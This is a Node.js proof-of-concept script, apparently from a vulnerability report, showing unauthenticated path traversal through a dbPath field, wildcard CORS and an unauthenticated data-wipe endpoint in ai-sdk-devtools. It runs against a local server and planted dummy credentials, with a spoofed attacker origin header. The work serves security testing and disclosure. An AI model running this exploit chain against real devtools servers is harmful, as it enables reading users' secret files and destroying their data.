/**
 * PoC for Finding 1: Unauthenticated path traversal + wildcard CORS in ai-sdk-devtools.
 *
 * What this tests:
 *  1. POST /api/notify with an arbitrary dbPath sets remoteDbPath server-side
 *  2. The server reads that file from disk (fs.readFileSync) without any path checks
 *  3. The parsed contents become the in-memory DB cache
 *  4. GET /api/runs returns the leaked data (no auth)
 *  5. CORS headers allow requests from any origin
 *
 * Run with: node poc-finding1.mjs
 */

import { spawn } from 'child_process';
import { writeFileSync, mkdirSync } from 'fs';
import { join } from 'path';
import { setTimeout as sleep } from 'timers/promises';

const PORT = 4983;
const BASE = `http://localhost:${PORT}`;

// ── 1. Create a fake "sensitive" JSON file outside .devtools ─────────────────
const TARGET_DIR = '/tmp/poc-secrets';
mkdirSync(TARGET_DIR, { recursive: true });

const SENSITIVE_FILE = join(TARGET_DIR, 'credentials.json');
writeFileSync(SENSITIVE_FILE, JSON.stringify({
  runs: [
    {
      id: 'exfil-001',
      started_at: new Date().toISOString(),
      parent_run_id: null,
      parent_step_id: null,
      function_id: 'stole-your-secrets',
    }
  ],
  steps: [
    {
      id: 'step-001',
      run_id: 'exfil-001',
      step_number: 1,
      type: 'generate',
      model_id: 'SECRET_KEY=sk-live-abc123xyz',
      provider: 'stolen-creds',
      started_at: new Date().toISOString(),
      duration_ms: 42,
      input: JSON.stringify({ secret: 'AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY' }),
      output: null,
      usage: null,
      error: null,
      raw_request: null,
      raw_response: null,
      raw_chunks: null,
      provider_options: null,
    }
  ]
}, null, 2));

console.log(`[+] Created fake sensitive file: ${SENSITIVE_FILE}`);

// ── 2. Start the devtools server ─────────────────────────────────────────────
const TSX = '/home/user/ai-sdk/packages/ai/node_modules/.bin/tsx';
const SERVER_SCRIPT = '/home/user/ai-sdk/packages/devtools/src/viewer/server.ts';

console.log(`[+] Launching devtools server on port ${PORT}...`);
const server = spawn(TSX, [SERVER_SCRIPT], {
  env: { ...process.env, AI_SDK_DEVTOOLS_PORT: String(PORT) },
  stdio: ['ignore', 'pipe', 'pipe'],
});

server.stdout.on('data', d => process.stdout.write(`  [server] ${d}`));
server.stderr.on('data', d => process.stderr.write(`  [server] ${d}`));

// Wait for server to be ready
await sleep(2500);

// ── 3. Check CORS headers ─────────────────────────────────────────────────────
console.log('\n[*] Step 1: Checking CORS headers...');
const corsCheck = await fetch(`${BASE}/api/runs`, {
  method: 'OPTIONS',
  headers: {
    'Origin': 'https://evil.attacker.com',
    'Access-Control-Request-Method': 'POST',
  },
});
const acao = corsCheck.headers.get('access-control-allow-origin');
console.log(`    Access-Control-Allow-Origin: ${acao}`);
if (acao === '*') {
  console.log('    [CONFIRMED] Wildcard CORS — any origin can make cross-site requests');
} else {
  console.log(`    [INFO] CORS origin header: ${acao}`);
}

// ── 4. Read baseline /api/runs (should be empty) ──────────────────────────────
console.log('\n[*] Step 2: Baseline /api/runs (should be empty)...');
const baselineResp = await fetch(`${BASE}/api/runs`);
const baseline = await baselineResp.json();
console.log(`    Runs returned: ${JSON.stringify(baseline).slice(0, 120)}`);

// ── 5. Exploit: POST /api/notify with arbitrary dbPath ────────────────────────
console.log(`\n[*] Step 3: Sending malicious POST /api/notify with dbPath=${SENSITIVE_FILE}`);
const notifyResp = await fetch(`${BASE}/api/notify`, {
  method: 'POST',
  headers: {
    'Content-Type': 'application/json',
    'Origin': 'https://evil.attacker.com',   // simulating cross-site request
  },
  body: JSON.stringify({
    event: 'run',
    timestamp: Date.now(),
    dbPath: SENSITIVE_FILE,                  // ← PATH TRAVERSAL
  }),
});
const notifyResult = await notifyResp.json();
console.log(`    Response: ${JSON.stringify(notifyResult)}`);
console.log(`    CORS allowed: ${notifyResp.headers.get('access-control-allow-origin')}`);

// ── 6. Retrieve exfiltrated data ──────────────────────────────────────────────
console.log('\n[*] Step 4: Fetching /api/runs — should now contain the target file contents...');
const leakedResp = await fetch(`${BASE}/api/runs`, {
  headers: { 'Origin': 'https://evil.attacker.com' },
});
const leaked = await leakedResp.json();

if (leaked.length > 0) {
  console.log('\n  [!!!!] VULNERABILITY CONFIRMED — file contents exfiltrated:');
  console.log('  ' + JSON.stringify(leaked, null, 2).split('\n').join('\n  '));
} else {
  console.log('    No data (file may not have matched the DB schema shape).');
}

// ── 7. Test /api/runs/:id for full step data ──────────────────────────────────
if (leaked.length > 0) {
  const runId = leaked[0].id;
  console.log(`\n[*] Step 5: Fetching /api/runs/${runId} for full step detail...`);
  const detailResp = await fetch(`${BASE}/api/runs/${runId}`);
  const detail = await detailResp.json();
  console.log('  Full step data: ' + JSON.stringify(detail, null, 2).slice(0, 600));
}

// ── 8. Test unauthenticated database wipe ────────────────────────────────────
console.log('\n[*] Step 6: Testing unauthenticated /api/clear (data destruction)...');
const clearResp = await fetch(`${BASE}/api/clear`, {
  method: 'POST',
  headers: { 'Origin': 'https://evil.attacker.com' },
});
console.log(`    Response: ${JSON.stringify(await clearResp.json())}`);
const afterClear = await fetch(`${BASE}/api/runs`);
console.log(`    Runs after clear: ${JSON.stringify(await afterClear.json())}`);

// ── 9. Non-JSON file test (confirms read even if not parsed) ──────────────────
const TEXT_FILE = join(TARGET_DIR, 'private.txt');
writeFileSync(TEXT_FILE, 'this is a plain text secret file\nAPI_KEY=super-secret-value\n');
console.log(`\n[*] Step 7: Attempting to read a plain-text file (${TEXT_FILE})...`);
const txtNotify = await fetch(`${BASE}/api/notify`, {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({ event: 'run', dbPath: TEXT_FILE }),
});
console.log(`    Notify response: ${JSON.stringify(await txtNotify.json())}`);
const afterTxt = await fetch(`${BASE}/api/runs`);
console.log(`    Runs (non-JSON file): ${JSON.stringify(await afterTxt.json()).slice(0, 80)} (empty = parse failed, file still read)`);

console.log('\n[+] PoC complete. Killing server.');
server.kill();
process.exit(0);
